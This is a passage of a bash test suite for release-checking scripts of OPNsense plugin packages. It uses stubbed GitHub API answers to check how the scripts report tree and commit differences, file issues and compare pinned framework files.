	jq -nc --arg a "$1" --arg o "${2:-o1}" '{sha: "t", truncated: false, tree: [
		{path: "net", type: "tree", sha: "n1"}, {path: "net/alpha", type: "tree", sha: $a},
		{path: "net/alpha/Makefile", type: "blob", sha: "b1"}, {path: "dns/other", type: "tree", sha: $o}]}'
}
# cfdir: a release of os-alpha built from $rel40, and a main whose net/alpha is the same tree
cfdir() {
	reset_stub
	rm -rf "$T/cf"
	mkdir -p "$T/cf"
	mkpkg "$T/cf/published.pkg" "$base"
	printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n\nsha256: x\n' "$rel40" "$pin" >"$T/cf/notes"
	echo os-alpha-1.0 >"$T/cf/tag"
	mkpkg "$T/cf/fresh.pkg" "$base"
	mkpkg "$T/cf/rebased.pkg" "$base"
	echo "Built from Org/plugins, net/alpha, commit $new40, in opnsense/plugins $pin." >"$T/cf/fresh.source"
	mkdir -p "$STUB/gitcommits/Org/plugins"
	echo "{\"sha\":\"$rel40\",\"tree\":{\"sha\":\"$reltree\"}}" >"$STUB/gitcommits/Org/plugins/$rel40.json"
	tree_json a1 >"$STUB/trees/Org/plugins/$reltree.json"
	tree_json a1 >"$STUB/trees/Org/plugins/main.json"
	: >"$STUB/api_calls"
}
cfdir
expect_eq "findings: all the same" "$(fd)" "rc=0"
mkpkg "$T/cf/rebased.pkg" "$(mod '.scripts["post-install"] = "echo new"')"
expect_eq "findings: upstream master's framework changes a script" "$(fd)" \
	$'MATERIAL: upstream master\'s framework would change script post-install: changed; publish refuses until FRAMEWORK moves (README: The pinned framework)\nrc=1'
cfdir
mkpkg "$T/cf/fresh.pkg" "$(mod '.annotations.product_abi = "27.1"')"
mkpkg "$T/cf/rebased.pkg" "$(mod '.annotations.product_abi = "27.1"')"
expect_eq "findings: a difference both builds show is reported once" "$(fd)" \
	$'MATERIAL: a publish now would change product_abi: "26.7" -> "27.1"\nrc=1'
cfdir
rm "$T/cf/fresh.pkg"
echo "make: error 1" >"$T/cf/fresh.tail"
expect_eq "findings: a failed build is material, with the end of its log" "$(fd)" \
	$'MATERIAL: building main as a publish would failed; the end of its log:\nLOG: make: error 1\nrc=1'
cfdir
echo "garbage" >"$T/cf/fresh.pkg"
mkpkg "$T/cf/rebased.pkg" "$(mod '.annotations.product_abi = "27.1"')"
expect_eq "findings: when the as-published build cannot be compared, rebased differences are not blamed on Mk/" "$(fd)" \
	$'MATERIAL: the build as a publish would make it could not be compared with the release\nMATERIAL: a build in upstream master\'s framework differs from the release in product_abi: "26.7" -> "27.1" (the as-published build could not be compared)\nrc=1'
# the "." row keeps comparing the release's commit with the branch head's
cfdir
printf 'Built from Org/repo, vendor/v, commit 1111111aaaa (workflow run at 3333333cccc), in opnsense/plugins %s.\n\nsha256: x\n' "$pin" >"$T/cf/notes"
echo "Built from Org/repo, vendor/v, commit 2222222bbbb (workflow run at 4444444dddd), in opnsense/plugins $pin." >"$T/cf/fresh.source"
expect_eq "findings: the \".\" row: unreleased commits are a note" "$(fd os-vendor)" \
	$'NOTE: main has commits after its release (release 1111111aaaa, main head 2222222bbbb)\nrc=0'
printf 'Built from Org/repo, vendor/v, in opnsense/plugins %s.\n\nsha256: x\n' "$pin" >"$T/cf/notes"
expect_eq "findings: the \".\" row: a release whose notes hold no commit is MATERIAL" "$(fd os-vendor)" \
	$'MATERIAL: cannot read the commit of release os-alpha-1.0: its source line holds no commit\nrc=1'
expect_eq "findings: the \".\" row reads no tree" "$(wc -c <"$STUB/api_calls" | tr -d ' ')" "0"
# the release notes shapes live when the canary first reads them (first lines, verbatim)
live_vendor='Built from LegoTypes/opnsense-repo, vendor/legotypes, commit 34396b719ec8f9c32efb6c976212e61659f652f4 (workflow run at d8c3ad9c0bceaaa624ca2c8f31a9d07c57bf611c), in LegoTypes/plugins master 3afd667df9bc8043d6b1a578bd63b6e4b49616d8.'
cfdir
printf '%s\n\nabi: FreeBSD:15:amd64\n' "$live_vendor" >"$T/cf/notes"
echo "Built from LegoTypes/opnsense-repo, vendor/legotypes, commit 34396b719ec8f9c32efb6c976212e61659f652f4 (workflow run at 5555555555555555555555555555555555555555), in opnsense/plugins $pin." >"$T/cf/fresh.source"
echo os-legotypes-1.2 >"$T/cf/tag"
expect_eq "findings: the live os-legotypes release line, the same commit as the fresh build's: no NOTE, no MATERIAL" \
	"$(fd os-vendor) $(wc -c <"$STUB/api_calls" | tr -d ' ')" "rc=0 0"
# a plugin release as it is live: the retired fork's branch and commit, which the repository does not hold
live_mac=aff7dd2f49646aff8e8ac6fef89dbd116e54da47
cfdir
printf 'Built from LegoTypes/plugins, branch add-mac-alias-cache, commit %s.\n\nsha256: x\n' "$live_mac" >"$T/cf/notes"
echo os-mac-alias-cache-1.1_1 >"$T/cf/tag"
expect_eq "findings: the live plugin release line, its commit absent (git/commits 404): the NOTE alone" "$(fd)" \
	$'NOTE: release os-mac-alias-cache-1.1_1 was built from a commit this repository does not hold (the retired fork); its next publish replaces it\nrc=0'
cfdir
rm "$T/cf/published.pkg" "$T/cf/notes"
expect_eq "findings: no release yet is a note" "$(fd)" $'NOTE: os-alpha has no release yet; nothing to compare\nrc=0'

# by directory: the tree of net/alpha at the release's commit and at main's head
cfdir
tree_json a1 o2 >"$STUB/trees/Org/plugins/main.json"
expect_eq "canary NOTE: silent when only another directory changed on main" "$(fd)" "rc=0"
expect_eq "canary NOTE: main's tree, the release commit, and its tree were read, by the directory's entry" \
	"$(cat "$STUB/api_calls")" "repos/Org/plugins/git/trees/main?recursive=1
repos/Org/plugins/git/commits/$rel40
repos/Org/plugins/git/trees/$reltree?recursive=1"
cfdir
tree_json a2 >"$STUB/trees/Org/plugins/main.json"
echo "[{\"sha\":\"abcdef0123456789abcdef0123456789abcdef01\"}]" >"$STUB/commits/Org/plugins/net_alpha.json"
expect_eq "canary NOTE: names the newest commit that changed the directory" "$(fd)" \
	$'NOTE: net/alpha has changed on main since release os-alpha-1.0 (built from 111111111); the newest change is abcdef012\nrc=0'
expect_eq "canary NOTE: the newest commit is asked of main, for the directory, one" \
	"$(tail -n 1 "$STUB/api_calls")" "repos/Org/plugins/commits?sha=main&path=net/alpha&per_page=1"
# a release commit the repository does not hold: git/commits answers 404 (git/trees?recursive=1 answers 422, which
# is "cannot read" like any other status), and only that 404 is the NOTE, after main has been read
cfdir
rm "$STUB/gitcommits/Org/plugins/$rel40.json"
expect_eq "canary NOTE: a release commit the repository does not hold" "$(fd)" \
	$'NOTE: release os-alpha-1.0 was built from a commit this repository does not hold (the retired fork); its next publish replaces it\nrc=0'
expect_eq "canary NOTE: a release commit the repository does not hold is asked of git/commits, after main" \
	"$(cat "$STUB/api_calls")" "repos/Org/plugins/git/trees/main?recursive=1
repos/Org/plugins/git/commits/$rel40"
cfdir
rm "$STUB/gitcommits/Org/plugins/$rel40.json" "$STUB/trees/Org/plugins/main.json"
expect_eq "canary: a release commit not held, with main unreadable (a missing repository), is MATERIAL, not the NOTE" "$(fd)" \
	"MATERIAL: cannot read net/alpha at main in Org/plugins (HTTP 404)
rc=1"
for code in 403 429 500 502 422; do
	cfdir
	echo "$code" >"$STUB/gitcommits/Org/plugins/$rel40.json.status"
	expect_eq "canary: the release commit lookup answering $code is MATERIAL \"cannot read\"" "$(fd)" \
		"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (HTTP $code)
rc=1"
done
cfdir
echo "{\"sha\":\"$rel40\"}" >"$STUB/gitcommits/Org/plugins/$rel40.json"
expect_eq "canary: a release commit without a tree is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (no tree in the commit)
rc=1"
for code in 404 403 429 500 502 422; do
	cfdir
	echo "$code" >"$STUB/trees/Org/plugins/$reltree.json.status"
	expect_eq "canary: the release's tree answering $code is MATERIAL \"cannot read\", never the NOTE" "$(fd)" \
		"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (HTTP $code)
rc=1"
done
cfdir
rm "$STUB/trees/Org/plugins/$reltree.json"
expect_eq "canary: a stray 422 from the trees API (the tree is not held) is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (HTTP 422)
rc=1"
cfdir
jq '.truncated = true' <<<"$(tree_json a1)" >"$STUB/trees/Org/plugins/$reltree.json"
expect_eq "canary: a truncated tree is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (the answer is truncated)
rc=1"
cfdir
jq 'del(.truncated)' <<<"$(tree_json a1)" >"$STUB/trees/Org/plugins/$reltree.json"
expect_eq "canary: a tree answer without truncated is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (the answer is truncated)
rc=1"
cfdir
jq '.truncated = null' <<<"$(tree_json a1)" >"$STUB/trees/Org/plugins/$reltree.json"
expect_eq "canary: a tree answer with truncated null is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (the answer is truncated)
rc=1"
cfdir
jq 'del(.tree[] | select(.path == "net/alpha"))' <<<"$(tree_json a1)" >"$STUB/trees/Org/plugins/$reltree.json"
expect_eq "canary: a tree without the directory is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at the commit 111111111 of release os-alpha-1.0 in Org/plugins (no such directory in the tree)
rc=1"
for code in 404 403 429 500; do
	cfdir
	echo "$code" >"$STUB/trees/Org/plugins/main.json.status"
	expect_eq "canary: main's tree answering $code is MATERIAL \"cannot read\", never a NOTE" "$(fd)" \
		"MATERIAL: cannot read net/alpha at main in Org/plugins (HTTP $code)
rc=1"
done
cfdir
jq 'del(.truncated)' <<<"$(tree_json a1)" >"$STUB/trees/Org/plugins/main.json"
expect_eq "canary: main's tree without truncated is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read net/alpha at main in Org/plugins (the answer is truncated)
rc=1"
for code in 404 403 500; do
	cfdir
	tree_json a2 >"$STUB/trees/Org/plugins/main.json"
	echo "$code" >"$STUB/commits/Org/plugins/net_alpha.json.status"
	expect_eq "canary: the newest-commit lookup answering $code is MATERIAL \"cannot read\"" "$(fd)" \
		"MATERIAL: cannot read the newest commit that changed net/alpha on main in Org/plugins (HTTP $code)
rc=1"
done
cfdir
tree_json a2 >"$STUB/trees/Org/plugins/main.json"
echo '[]' >"$STUB/commits/Org/plugins/net_alpha.json"
expect_eq "canary: no commit for a changed directory is MATERIAL \"cannot read\"" "$(fd)" \
	"MATERIAL: cannot read the newest commit that changed net/alpha on main in Org/plugins (no commit in the answer)
rc=1"
# the status is the HTTP status line's, never gh's exit code: an exit 1 with a 200 line is read as the answer
# (gh exits 1 for a 404 too), and a missing status line is "cannot read"
cfdir
printf '#!/bin/sh\nexit 1\n' >"$T/ghdead"
mkdir -p "$T/ghshim"
cp "$T/ghdead" "$T/ghshim/gh"
chmod 755 "$T/ghshim/gh"
expect_eq "canary: an answer with no status line is MATERIAL \"cannot read\"" "$(PATH="$T/ghshim:$PATH" fd)" \
	"MATERIAL: cannot read net/alpha at main in Org/plugins (no HTTP status)
rc=1"
# the source line's commit is read exactly: one "commit <40 hex digits>"
for line in "Built from Org/plugins, net/alpha, in opnsense/plugins $pin." \
	"Built from Org/plugins, net/alpha, commit $rel40, in opnsense/plugins $pin, commit $new40." \
	"Built from Org/plugins, net/alpha, commit ${rel40:0:9}, in opnsense/plugins $pin." \
	"Built from Org/plugins, net/alpha, commit ${rel40}0, in opnsense/plugins $pin." \
	"Built from Org/plugins, net/alpha, commit ABCDEF0123456789ABCDEF0123456789ABCDEF01, in opnsense/plugins $pin." \
	"Built from Org/plugins, net/alpha, commit $rel40 commit $rel40, in opnsense/plugins $pin." \
	"Built from Org/plugins, net/alpha, commit $rel40, in opnsense/plugins $pin (commit message)."; do
	cfdir
	printf '%s\n\nsha256: x\n' "$line" >"$T/cf/notes"
	expect_eq "canary-findings: the source line's commit is read exactly: [$line]" "$(fd)" \
		"MATERIAL: cannot read the commit of release os-alpha-1.0: its source line must hold exactly one commit <40 hex digits>
rc=1"
	expect_eq "canary-findings: the source line's commit is read exactly: no tree is asked for" "$(wc -c <"$STUB/api_calls" | tr -d ' ')" "0"
done
cfdir
printf '\n\nBuilt from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n' "$rel40" "$pin" >"$T/cf/notes"
expect_eq "canary-findings: the source line's commit is read from the first line only" "$(fd)" \
	"MATERIAL: cannot read the commit of release os-alpha-1.0: its source line must hold exactly one commit <40 hex digits>
rc=1"

crep() { bash "$root/scripts/canary-report.sh" "canary: os-alpha" "$T/findings" "https://run/1"; }
reset_stub
printf 'MATERIAL: build failed\nLOG: cc: error one\nLOG: *** Error code 1\n' >"$T/findings"
crep >/dev/null
expect_eq "report: log lines become one code block" "$(sed -n '/^```$/,/^```$/p' "$STUB/issue_calls" | tr '\n' '|')" \
	'```|cc: error one|*** Error code 1|```|'
: >"$STUB/issue_calls"
printf 'MATERIAL: build failed\nLOG: a ``` b\nLOG: c ````` d\nLOG: ok\n' >"$T/findings"
crep >/dev/null
expect_eq "report: a log line with backticks cannot close the block" \
	"$(sed -n '/^``````$/,$p' "$STUB/issue_calls" | tr '\n' '|' | sed 's/Run:.*//')" \
	'``````|a ``` b|c ````` d|ok|``````|'"|"
: >"$STUB/issue_calls"
{ echo "MATERIAL: build failed"; for i in $(seq 1 3000); do printf 'LOG: %050d\n' "$i"; done; } >"$T/findings"
crep >/dev/null
expect_eq "report: the body stays under GitHub's limit" "$(($(wc -c <"$STUB/issue_calls") < 65000))" "1"
# a cut body closes the block it cuts, whatever the length of its fence, and the note stays outside it
cutbody() { sed '1s/^create|[^|]*|//' "$STUB/issue_calls"; }
cutnote="(cut: the full log is in the run's canary artifact)"
: >"$STUB/issue_calls"
{ echo "MATERIAL: build failed"; for i in $(seq 1 3000); do printf 'LOG: %050d ````` x\n' "$i"; done; } >"$T/findings"
crep >/dev/null
o=$(cutbody | outside)
expect_eq "report: a cut inside a six-backtick block closes it, the note outside" \
	"$(grep -c UNCLOSED <<<"$o") $(grep -cxF "$cutnote" <<<"$o")" "0 1"
expect_eq "report: and stays under GitHub's limit" "$(($(cutbody | wc -c) < 65000))" "1"
: >"$STUB/issue_calls"
{
	echo "MATERIAL: build failed"
	printf 'LOG: a %s b\n' "$(head -c 61000 /dev/zero | tr '\0' '`')"
	echo "LOG: ok"
} >"$T/findings"
crep >/dev/null
o=$(cutbody | outside)
expect_eq "report: a fence longer than the limit: the cut leaves the block out, the note outside" \
	"$(grep -c UNCLOSED <<<"$o") $(grep -cxF "$cutnote" <<<"$o") $(($(cutbody | wc -c) < 65000))" "0 1 1"
reset_stub
printf 'MATERIAL: x\nNOTE: y\n' >"$T/findings"
expect_eq "report: opens an issue" "$(crep)" "opened"
expect_eq "report: the issue" "$(cut -s -d'|' -f1,2 "$STUB/issue_calls")" "create|canary: os-alpha"
expect_eq "report: the body lists the findings" "$(grep -c '^- \*\*MATERIAL\*\*: x$' "$STUB/issue_calls")" "1"
echo '[{"number":7,"title":"canary: os-alpha"},{"number":8,"title":"canary: os-beta"}]' >"$STUB/issues.json"
: >"$STUB/issue_calls"
expect_eq "report: updates the open one" "$(crep)" "updated"
expect_eq "report: the edit" "$(cut -s -d'|' -f1,2 "$STUB/issue_calls")" "edit|7"
printf 'NOTE: y\n' >"$T/findings"
: >"$STUB/issue_calls"
expect_eq "report: closes it when clean" "$(crep)" "closed"
expect_eq "report: the close" "$(cut -s -d'|' -f1,2 "$STUB/issue_calls")" "close|7"
echo '[]' >"$STUB/issues.json"
expect_eq "report: clean, nothing open" "$(crep)" "clean"
printf 'MATERIAL: x\n' >"$T/findings"
touch "$STUB/fail_issues"
: >"$STUB/issue_calls"
expect_fail "report: the issue list unreadable" crep
expect_eq "report: no duplicate opened when the list fails" "$(cat "$STUB/issue_calls")" ""
rm "$STUB/fail_issues"
echo '[{"number":7,"title":"canary: os-alpha"},{"number":9,"title":"canary: os-alpha"}]' >"$STUB/issues.json"
expect_fail "report: two open issues with one title" crep

# --- canary-constants.sh: verify-payload.sh's copies against opnsense/plugins master and the pinned framework ----
reset_stub
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
ccs() { bash "$S/canary-constants.sh"; echo "rc=$?"; }
raw_pin="$STUB/raw/opnsense/plugins/$pin"
raw_master="$STUB/raw/opnsense/plugins/master"
pinlabel="the pinned opnsense/plugins $pin"
expect_eq "constants: master and the pin hold the copies (a keyword's comments aside)" "$(ccs)" "rc=0"
expect_eq "canary-constants: compares the copies with upstream master and with the pinned framework" \
	"$(for r in master "$pin"; do for d in Templates Keywords; do grep -cxF "repos/opnsense/plugins/contents/$d?ref=$r" "$STUB/api_calls"; done; done | tr '\n' ' ')$(grep -cxF "repos/opnsense/plugins/compare/$pin...master?per_page=1" "$STUB/api_calls")" \
	"1 1 1 1 1"
expect_eq "canary-constants: no LegoTypes/plugins read" \
	"$(grep -c 'LegoTypes' "$STUB/api_calls") $(grep -c 'LegoTypes/plugins' "$S/canary-constants.sh")" "0 0"
# the pin's copies differing are material: a package built in the pin fails the payload check
sed 's/cp -p/cp -f/' "$updir/Keywords/shadow.ucl" >"$raw_pin/Keywords/shadow.ucl"
expect_eq "constants: a keyword whose script body differs at the pin" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/shadow.ucl differs from verify-payload.sh\'s copy in its flags or script bodies\nrc=1'
{ cat "$updir/Keywords/shadow.ucl"; printf 'post-deinstall: <<EOD\n  rm -f /tmp/x\nEOD\n'; } >"$raw_pin/Keywords/shadow.ucl"
expect_eq "constants: a keyword that adds to another script" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/shadow.ucl differs from verify-payload.sh\'s copy in its flags or script bodies\nrc=1'
{ cat "$updir/Keywords/shadow.ucl"; printf 'preformat_arguments: true\n'; } >"$raw_pin/Keywords/shadow.ucl"
expect_eq "constants: a keyword with a key verify-payload.sh does not model" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/shadow.ucl is not in the form verify-payload.sh models (comments, actions: [file(1)], arguments: true and script bodies)\nrc=1'
{ cat "$updir/Keywords/shadow.ucl"; printf 'actions: [file(1)]\n'; } >"$raw_pin/Keywords/shadow.ucl"
expect_eq "constants: a keyword that repeats a flag" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/shadow.ucl is not in the form verify-payload.sh models (comments, actions: [file(1)], arguments: true and script bodies)\nrc=1'
{ printf '# \000\n'; cat "$updir/Keywords/shadow.ucl"; } >"$raw_pin/Keywords/shadow.ucl"
expect_eq "constants: a keyword with a NUL in a comment" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/shadow.ucl is not in the form verify-payload.sh models (comments, actions: [file(1)], arguments: true and script bodies)\nrc=1'
reset_stub
touch "$STUB/raw/opnsense/plugins/master/Templates/models.stream"
expect_eq "constants: a 50 MB file is reported over 64 KiB, its download cut off" "$(ccs) $(cat "$STUB/stream")" \
	$'MATERIAL: opnsense/plugins master\'s Templates/models is over 64 KiB: it was not compared\nrc=1 cut'
reset_stub
printf '# a new first line\n' | cat - "$updir/Keywords/sample.ucl" >"$STUB/raw/opnsense/plugins/master/Keywords/sample.ucl"
printf '# a new first line\n' | cat - "$updir/Keywords/sample.ucl" >"$STUB/raw/opnsense/plugins/$pin/Keywords/sample.ucl"
expect_eq "constants: a keyword whose comments change is not reported" "$(ccs)" "rc=0"
printf 'if true; then /usr/local/etc/rc.d/configd restart; fi\n' >"$STUB/raw/opnsense/plugins/$pin/Templates/actions.d"
expect_eq "constants: a template that differs at the pin" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Templates/actions.d differs from verify-payload.sh\'s copy\nrc=1'
# master past the pin: a NOTE naming both; a difference the pin shows too is not blamed on master
reset_stub
printf 'if true; then /usr/local/etc/rc.d/configd restart; fi\n' >"$raw_master/Templates/actions.d"
expect_eq "canary-constants: upstream master past the pin is a NOTE naming both" "$(ccs)" \
	$'NOTE: opnsense/plugins master\'s Templates/actions.d differs from verify-payload.sh\'s copy; master is past the pinned framework '"$pin"$'\nrc=0'
sed 's/cp -p/cp -f/' "$updir/Keywords/shadow.ucl" >"$raw_master/Keywords/shadow.ucl"
jq -c '. + [{name: "pkgdeps.ucl", type: "file"}]' <<<"$up_keywords" >"$STUB/contents/opnsense/plugins/master/Keywords"
expect_eq "canary-constants: master's other differences are NOTEs too" "$(ccs)" \
	$'NOTE: opnsense/plugins master\'s Templates/actions.d differs from verify-payload.sh\'s copy; master is past the pinned framework '"$pin"$'\nNOTE: opnsense/plugins master\'s Keywords/ holds pkgdeps.ucl, which verify-payload.sh has no copy of; master is past the pinned framework '"$pin"$'\nNOTE: opnsense/plugins master\'s Keywords/shadow.ucl differs from verify-payload.sh\'s copy in its flags or script bodies; master is past the pinned framework '"$pin"$'\nrc=0'
cp "$raw_master/Templates/actions.d" "$raw_pin/Templates/actions.d"
expect_eq "constants: a difference the pin shows too is reported once, for the pin" \
	"$(ccs | grep -c "Templates/actions.d")" "1"
reset_stub
head -c 70000 /dev/zero | tr '\0' '#' >"$raw_master/Keywords/sample.ucl"
rm "$raw_pin/Templates/models"
expect_eq "constants: a file too large or that cannot be read" "$(ccs)" \
	$'MATERIAL: cannot read Templates/models of '"$pinlabel"$': it was not compared\nMATERIAL: opnsense/plugins master\'s Keywords/sample.ucl is over 64 KiB: it was not compared\nrc=1'
reset_stub
touch "$raw_pin/Templates/models.nohdrend"
expect_eq "constants: a raw answer whose headers never end is MATERIAL \"cannot read\"" "$(ccs)" \
	$'MATERIAL: cannot read Templates/models of '"$pinlabel"$': it was not compared\nrc=1'
reset_stub
jq -c '. + [{name: "pkgdeps.ucl", type: "file"}]' <<<"$up_keywords" >"$STUB/contents/opnsense/plugins/$pin/Keywords"
expect_eq "constants: a file the pin adds" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Keywords/ holds pkgdeps.ucl, which verify-payload.sh has no copy of\nrc=1'
jq -c 'map(select(.name != "rc.loader.d"))' <<<"$up_templates" >"$STUB/contents/opnsense/plugins/$pin/Templates"
jq -c '. + [{name: "a`b", type: "file"}, {name: "x\tfile\tshadow.ucl", type: "file"}, {name: "y\nfile shadow.ucl", type: "file"}, {name: "shadow.ucl\n", type: "file"}]' \
	<<<"$up_keywords" >"$STUB/contents/opnsense/plugins/$pin/Keywords"
expect_eq "constants: a file the pin lacks, and names that are not plain, a tab or a newline in them" "$(ccs)" \
	"MATERIAL: $pinlabel's Templates/ lacks rc.loader.d, which verify-payload.sh copies
MATERIAL: $pinlabel's Keywords/ holds a file whose name is not plain, which verify-payload.sh has no copy of
MATERIAL: $pinlabel's Keywords/ holds a file whose name is not plain, which verify-payload.sh has no copy of
MATERIAL: $pinlabel's Keywords/ holds a file whose name is not plain, which verify-payload.sh has no copy of
MATERIAL: $pinlabel's Keywords/ holds a file whose name is not plain, which verify-payload.sh has no copy of
rc=1"
reset_stub
jq -c '(.[] | select(.name == "models") | .type) = "dir"' <<<"$up_templates" >"$STUB/contents/opnsense/plugins/$pin/Templates"
jq -c '(.[] | select(.name == "shadow.ucl") | .type) = "file\nfile"' <<<"$up_keywords" >"$STUB/contents/opnsense/plugins/master/Keywords"
expect_eq "constants: a copied name that is a directory at the pin, or of a type that is not plain at master" "$(ccs)" \
	$'MATERIAL: '"$pinlabel"$'\'s Templates/models is not a file (dir)\nNOTE: opnsense/plugins master\'s Keywords/shadow.ucl is not a file (a type that is not plain); master is past the pinned framework '"$pin"$'\nrc=1'
reset_stub
rm "$STUB/contents/opnsense/plugins/master/Templates"
printf 'not json\n' >"$STUB/contents/opnsense/plugins/$pin/Keywords"
expect_eq "constants: listings that cannot be read" "$(ccs)" \
	$'MATERIAL: cannot read Keywords/ of '"$pinlabel"$': its copies were not compared\nMATERIAL: cannot read Templates/ of opnsense/plugins master: its copies were not compared\nrc=1'
# the pin must be an ancestor of master: ahead or identical passes; diverged, behind, 404 and an unreadable answer do not
reset_stub
printf '{"status":"identical"}\n' >"$STUB/compare/opnsense/plugins/$pin...master.json"
expect_eq "canary-constants: a pinned FRAMEWORK identical to master passes" "$(ccs)" "rc=0"
for st in diverged behind; do
	printf '{"status":"%s"}\n' "$st" >"$STUB/compare/opnsense/plugins/$pin...master.json"
	expect_eq "canary-constants: a pinned FRAMEWORK that is not an ancestor of upstream master is MATERIAL ($st)" "$(ccs)" \
		"MATERIAL: the pinned framework $pin is not an ancestor of opnsense/plugins master (compare says $st)
rc=1"
done
printf '{"status":"surprise\\nahead"}\n' >"$STUB/compare/opnsense/plugins/$pin...master.json"
expect_eq "canary-constants: a compare status that is not plain is MATERIAL" "$(ccs)" \
	"MATERIAL: the pinned framework $pin is not an ancestor of opnsense/plugins master (compare says something that is not plain)
rc=1"
for code in 404 403 500; do
	reset_stub
	echo "$code" >"$STUB/compare/opnsense/plugins/$pin...master.json.status"
	expect_eq "canary-constants: a pinned FRAMEWORK that is not an ancestor of upstream master is MATERIAL (compare answers $code)" "$(ccs)" \
		"MATERIAL: cannot compare the pinned framework $pin with opnsense/plugins master (HTTP $code)
rc=1"
done
reset_stub
rm "$STUB/compare/opnsense/plugins/$pin...master.json"
expect_eq "canary-constants: a pinned FRAMEWORK unknown to upstream (404) is MATERIAL" "$(ccs)" \
	"MATERIAL: cannot compare the pinned framework $pin with opnsense/plugins master (HTTP 404)
rc=1"
reset_stub
expect_eq "constants: usage" "$(bash "$S/canary-constants.sh" x 2>/dev/null; echo "rc=$?")" "rc=2"
# an unexpected failure (here mktemp, as on a full disk) exits 2, never 1 without a finding
mkdir -p "$T/failshim"
printf '#!/bin/sh\nexit 1\n' >"$T/failshim/mktemp"
chmod 755 "$T/failshim/mktemp"
expect_eq "constants: a command that fails unexpectedly" "$(PATH="$T/failshim:$PATH" bash "$S/canary-constants.sh" 2>/dev/null; echo "rc=$?")" "rc=2"

# --- framework-current.sh: publish refuses a pin upstream master's framework has moved past ----------------
reset_stub
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
fwc() { bash "$S/framework-current.sh" "$@"; echo "rc=$?"; }
fwmoved() { echo "framework: upstream master $upmaster has moved $1/ past the pin $pin; move FRAMEWORK first (README: The pinned framework)"; }
fwok="framework: the pin $pin holds upstream master's Mk/, Keywords/, Templates/ and Scripts/ (master $upmaster)"
expect_eq "framework-current: the pin's four trees are master's" "$(fwc)" "$fwok"$'\nrc=0'
expect_eq "framework-current: master is read once, as a commit, and every later call names that commit" \
	"$(grep -c master "$STUB/api_calls") $(grep -cxF repos/opnsense/plugins/commits/heads/master "$STUB/api_calls") $(grep -cxF "repos/opnsense/plugins/git/trees/$upmaster" "$STUB/api_calls") $(grep -cxF "repos/opnsense/plugins/git/trees/$pin" "$STUB/api_calls") $(grep -cxF "repos/opnsense/plugins/compare/$pin...$upmaster?per_page=1" "$STUB/api_calls")" \
	"1 1 1 1 1"
fwtrees "$upmaster" a2 b1 c1 d1
expect_eq "framework-current: master's Mk/ moved" "$(fwc)" "$(fwmoved Mk)"$'\nrc=1'
fwtrees "$upmaster" a1 b2 c1 d1
expect_eq "framework-current: master's Keywords/ moved" "$(fwc)" "$(fwmoved Keywords)"$'\nrc=1'
fwtrees "$upmaster" a1 b1 c2 d2
expect_eq "framework-current: master's Templates/ and Scripts/ moved, one line each" "$(fwc)" "$(fwmoved Templates)
$(fwmoved Scripts)"$'\nrc=1'
fwtrees "$upmaster" a1 b1 c1 d1
# another directory moving (a plugin's) is not the framework
jq -c '.tree |= map(if .path == "net" then .sha = "e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1e1" else . end)' \
	"$STUB/roottrees/opnsense/plugins/$upmaster.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$upmaster.json"
expect_eq "framework-current: a plugin directory moving is not the framework" "$(fwc)" "$fwok"$'\nrc=0'
for st in diverged behind; do
	printf '{"status":"%s"}\n' "$st" >"$STUB/compare/opnsense/plugins/$pin...$upmaster.json"
	expect_eq "framework-current: a pin that is not an ancestor of master ($st)" "$(fwc)" \
		"framework: the pin $pin is not an ancestor of upstream master $upmaster (compare says $st)"$'\nrc=1'
done
printf '{"status":"identical"}\n' >"$STUB/compare/opnsense/plugins/$pin...$upmaster.json"
expect_eq "framework-current: the pin identical to master" "$(fwc)" "$fwok"$'\nrc=0'
printf '{"status":"ahead\\nx"}\n' >"$STUB/compare/opnsense/plugins/$pin...$upmaster.json"
expect_eq "framework-current: a compare status that is not plain cannot be read" "$(fwc)" \
	"framework: the compare of the pin $pin with opnsense/plugins master $upmaster has no plain status"$'\nrc=2'
# nothing unreadable passes: each refuses with exit 2 and one line naming the call
reset_stub
echo 500 >"$STUB/branchcommits/opnsense/plugins/master.json.status"
expect_eq "framework-current: master unreadable" "$(fwc)" "framework: cannot read opnsense/plugins master (HTTP 500)"$'\nrc=2'
reset_stub
printf '{"sha":"master"}\n' >"$STUB/branchcommits/opnsense/plugins/master.json"
expect_eq "framework-current: master's sha not hex" "$(fwc)" "framework: opnsense/plugins master's commit is not 40 lower-case hex digits"$'\nrc=2'
reset_stub
rm "$STUB/roottrees/opnsense/plugins/$pin.json"
